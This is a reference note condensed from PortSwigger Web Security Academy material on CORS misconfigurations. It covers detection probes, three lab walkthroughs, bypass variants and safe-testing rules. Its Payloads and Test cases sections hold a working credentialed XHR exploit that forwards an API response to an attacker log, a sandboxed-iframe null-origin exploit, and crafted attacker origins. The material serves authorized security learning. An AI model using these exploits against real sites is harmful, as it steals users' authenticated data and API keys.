# Cross-Origin Resource Sharing (CORS) Vulnerabilities

Reference-only distillation of PortSwigger Web Security Academy material.
This never grants authorization for any target. All techniques below assume
testing against your own accounts on a target you are authorized to test.

## Sources

Official PortSwigger Web Security Academy pages, read 2026-11-14:

- CORS topic page (read in full via page fetch):
  `https://portswigger.net/web-security/cors`
- Access-Control-Allow-Origin reference page (read in full via page fetch):
  `https://portswigger.net/web-security/cors/access-control-allow-origin`
- Learning path listing (official-page excerpts, used to verify the lab
  inventory and levels):
  `https://Portswigger.net/web-security/learning-paths/cors`
- Individual lab pages (official-page excerpts; full URLs in Coverage).

## When and where to test

CORS is a browser-enforced relaxation of the same-origin policy: a site
opts in to letting other origins read its responses. The vulnerability is
always in the *server's* origin policy, and the victim is always a user
whose browser is induced to visit an attacker page. Test:

- **Authenticated API/AJAX endpoints** that return sensitive data
  (`/accountDetails`, profile APIs, API-key endpoints) and are called
  from the application's own pages with credentials.
- **Any endpoint whose response carries `Access-Control-Allow-Origin`
  (ACAO) and `Access-Control-Allow-Credentials`** — the combination is
  what makes cross-origin credentialed reads possible.
- **Preflight behaviour** (OPTIONS requests with
  `Access-Control-Request-Method` / `Access-Control-Request-Headers`):
  what methods/headers the server authorizes cross-origin.
- **Subdomain trust relationships:** if the API trusts `*.target.com`,
  any subdomain (including one with XSS, or one served over HTTP) is a
  launchpad.
- **Internal/intranet applications** reached through a victim's browser:
  wildcard CORS without credentials still lets an external page use the
  victim's browser as a proxy into the intranet.

Mechanics (from the reference page): the browser sends an `Origin`
header; the server answers with `Access-Control-Allow-Origin`. A
wildcard `*` cannot be combined with credentials — so servers that need
credentials often *reflect* the request's Origin dynamically, which is
where misconfiguration creeps in. `https://*.domain` is not a valid ACAO
value. Preflight OPTIONS requests let the browser check permission
before sending the real request; `Access-Control-Max-Age` caches the
result. CORS is not CSRF protection and never replaces server-side
authorization.

## Detection probes

Ordered minimal to deep. All probes use your own authenticated session;
the question is always "which origins does the server trust with my
credentials?"

1. **Reflection probe.** Send your authenticated API request with
   `Origin: https://example.com`. If ACAO echoes `https://example.com`
   *and* `Access-Control-Allow-Credentials: true` is present, any site
   can read the response with the victim's credentials.
2. **Null-origin probe.** Send `Origin: null`. If ACAO reflects `null`
   with credentials allowed, sandboxed iframes / redirects / `file:`
   contexts can exploit it.
3. **Whitelist-boundary probes.** Try origins that probe the matching
   logic: suffix variants (`https://target.com.evil-user.net`), prefix
   variants (`https://eviltarget.com`, `https://target.com-attacker.com`),
   sibling subdomains, and case/encoding variants. A regex that matches
   "ends with target.com" or "contains target.com" will reflect some of
   these.
4. **Protocol probe.** Try the HTTP (not HTTPS) version of trusted
   origins/subdomains (`Origin: http://subdomain.target.com`). Trust
   that ignores scheme lets a network attacker (or an XSS on an HTTP
   page) reach the API.
5. **Subdomain audit.** Enumerate subdomains of the target; for each,
   check whether it is trusted by the API's CORS policy and whether it
   hosts XSS, user content, or HTTP-only pages. A trusted subdomain with
   XSS is equivalent to a CORS bypass.
6. **Preflight probe.** Send OPTIONS with
   `Access-Control-Request-Method` and custom
   `Access-Control-Request-Headers`; note which methods/headers are
   authorized and whether the preflight response also reflects
   arbitrary origins.
7. **No-credentials probe.** For intranet/internal targets, check for
   ACAO `*` without credentials: an external page can still issue
   requests through the victim's browser and read responses that need
   no authentication (internal network pivot pattern).
8. **Exploit confirmation (own browser only).** Host a page on an
   origin the probes showed as trusted; have *your own* browser visit
   it while logged in; confirm the page can read the API response with
   `withCredentials`. Never deliver the exploit to another user.

## Test cases

### 1. CORS vulnerability with basic origin reflection — Apprentice

- **Technique taught:** the server reflects any `Origin` into ACAO with
  credentials allowed, so any website can read authenticated responses.
- **Steps:** log in, find the AJAX call that fetches your sensitive
  data (`/accountDetails`) and note the `Access-Control-Allow-Credentials`
  header. Replay it with `Origin: https://example.com` and confirm the
  origin is reflected in ACAO. Host an exploit page that issues the
  same request with credentials (`withCredentials = true`) and
  exfiltrates the response text to your log; visiting it while logged
  in leaks the key.
- **Key payloads:** `Origin: https://example.com` probe; XHR with
  `withCredentials=true` to `/accountDetails`, response forwarded to
  `/log?key=<response>`.

### 2. CORS vulnerability with trusted null origin — Apprentice

- **Technique taught:** the server whitelists the `null` origin, which
  an attacker can generate with a sandboxed iframe.
- **Steps:** replay the data request with `Origin: null` and confirm
  ACAO reflects `null` with credentials allowed. Host an exploit page
  containing a sandboxed iframe (`sandbox="allow-scripts"`) whose
  content issues the credentialed request — sandboxed iframes send
  `Origin: null`. The iframe's script reads the response and forwards
  it to your log.
- **Key payloads:** `Origin: null` probe; `<iframe sandbox="allow-scripts"
  srcdoc="...credentialed XHR...">` exploit shape.

### 3. CORS vulnerability with trusted insecure protocols — Practitioner

- **Technique taught:** the server trusts all subdomains regardless of
  scheme, so an HTTP subdomain (or XSS on one) becomes the attack
  origin for the HTTPS API.
- **Steps:** replay the data request with
  `Origin: http://subdomain.<lab-domain>` and confirm reflection with
  credentials — the policy trusts HTTP subdomains too. Find the
  injection point into the insecure subdomain: a stock-check feature
  loaded over HTTP on a subdomain, with an XSS-able `productID`
  parameter. Deliver the XSS payload on the HTTP subdomain; the
  injected script runs in the trusted HTTP origin, issues the
  credentialed CORS request to the HTTPS API, and exfiltrates the
  administrator's API key to your log.
- **Key payloads:** `Origin: http://subdomain.<domain>` probe; XSS via
  `productID` on the HTTP subdomain carrying the credentialed CORS
  request.

## Bypass library

### Origin-trust variants

- **Arbitrary reflection:** any `Origin` echoed with credentials — the
  whole web is trusted.
- **Null origin:** `Origin: null` reflected; exploitable via sandboxed
  iframes, redirects, serialized origins, and `file:` contexts.
- **Insecure protocols:** trust ignores scheme; HTTP subdomains (MITM
  or XSS) attack HTTPS APIs.
- **Whitelist regex flaws:** suffix matching accepts
  `target.com.evil-user.net`; prefix matching accepts
  `eviltarget.com`; substring matching accepts anything containing the
  trusted string. Probe systematically with crafted origins.
- **Trusted-subdomain XSS:** a trusted subdomain with any XSS is a CORS
  bypass — the script runs in a trusted origin and reads the API.
- **Wildcard on intranets:** ACAO `*` without credentials still allows
  an external page to pivot through the victim's browser into internal
  applications and read unauthenticated internal responses.

### Exploit shapes

- **Credentialed XHR/fetch:** `withCredentials: true` /
  `credentials: 'include'`; read `responseText` and forward it to a
  logging endpoint.
- **Sandboxed iframe:** generates the `null` origin for null-trust
  policies.
- **Subdomain injection:** XSS or MITM on a trusted (sub)domain to run
  the credentialed request from a trusted origin.

## Payloads

- `Origin: https://example.com` (reflection probe).
- `Origin: null` (null-trust probe).
- `Origin: http://subdomain.target.com` (insecure-protocol probe).
- `Origin: https://target.com.evil-user.net`,
  `Origin: https://eviltarget.com` (whitelist-boundary probes).
- Preflight: `OPTIONS` + `Origin` +
  `Access-Control-Request-Method: GET` +
  `Access-Control-Request-Headers: <custom>`.
- XHR exploit core:
  `var req = new XMLHttpRequest(); req.onload = function(){ location = '/log?key=' + this.responseText; }; req.open('get', '<api-url>', true); req.withCredentials = true; req.send();`
- Sandboxed iframe: `<iframe sandbox="allow-scripts" srcdoc="<script>...XHR...</script>"></iframe>`.

## Impact notes

A confirmed finding in this lane typically proves one of:

- **Cross-origin data theft** — any website the victim visits can read
  authenticated API responses (API keys, profile data, account details)
  using the victim's credentials.
- **Trust-chain compromise** — a single trusted subdomain with XSS or an
  HTTP page defeats the API's origin policy entirely.
- **Internal network pivot** — wildcard CORS on internal apps lets an
  external page scan and read intranet resources through the victim's
  browser.

## Safe-testing notes

- Test CORS policies only with your own authenticated session and your
  own exploit pages, visited by your own browser. Never deliver a CORS
  exploit to another user.
- Do not perform MITM attacks on real networks; the insecure-protocol
  variant is proven by the reflection probe plus the existence of an
  HTTP/XSS injection point, not by intercepting real traffic.
- Stop at PII: if a probe returns another user's data, stop and record
  only the proof that the origin policy is misconfigured.
- A reflected origin without `Access-Control-Allow-Credentials: true`
  is usually not exploitable for authenticated data — verify the
  credentials flag before claiming impact, and note the distinction in
  any report.

## Coverage

- **Labs enumerated: 3** (all labs named in the task brief for this
  category, each verified against official pages).
- **Levels (verified in the official learning path):** basic origin
  reflection (Apprentice), trusted null origin (Apprentice), trusted
  insecure protocols (Practitioner).
- **Retired-lab question resolved:** a third-party list mentioned a
  fourth Expert lab, "CORS vulnerability with internal network pivot
  attack". The current official CORS learning path lists exactly 3
  labs; the only official-domain trace of the pivot lab is a 2023
  support-forum thread. It is treated as retired/removed and is NOT
  included as a test case. The intranet-pivot *technique* is still
  covered in the topic page and in the bypass library above.
- **Pages fetched in full:** CORS topic page; ACAO reference page.
- **Pages grounded via official-page search excerpts:** all 3 lab
  pages and the learning path.
- **Gaps:** none material for this category. The official "View all
  CORS labs" list page was not fetched; the inventory was verified via
  the learning path and individual lab pages instead.
- **Lab page URLs (verbatim, from search results):**
  - `https://portswigger.net/web-security/cors/lab-basic-origin-reflection-attack?ref=learnhacking.io`
  - `https://portswigger.net/web-security/cors/lab-null-origin-whitelisted-attack`
  - `https://portswigger.net/web-security/cors/lab-breaking-https-attack`
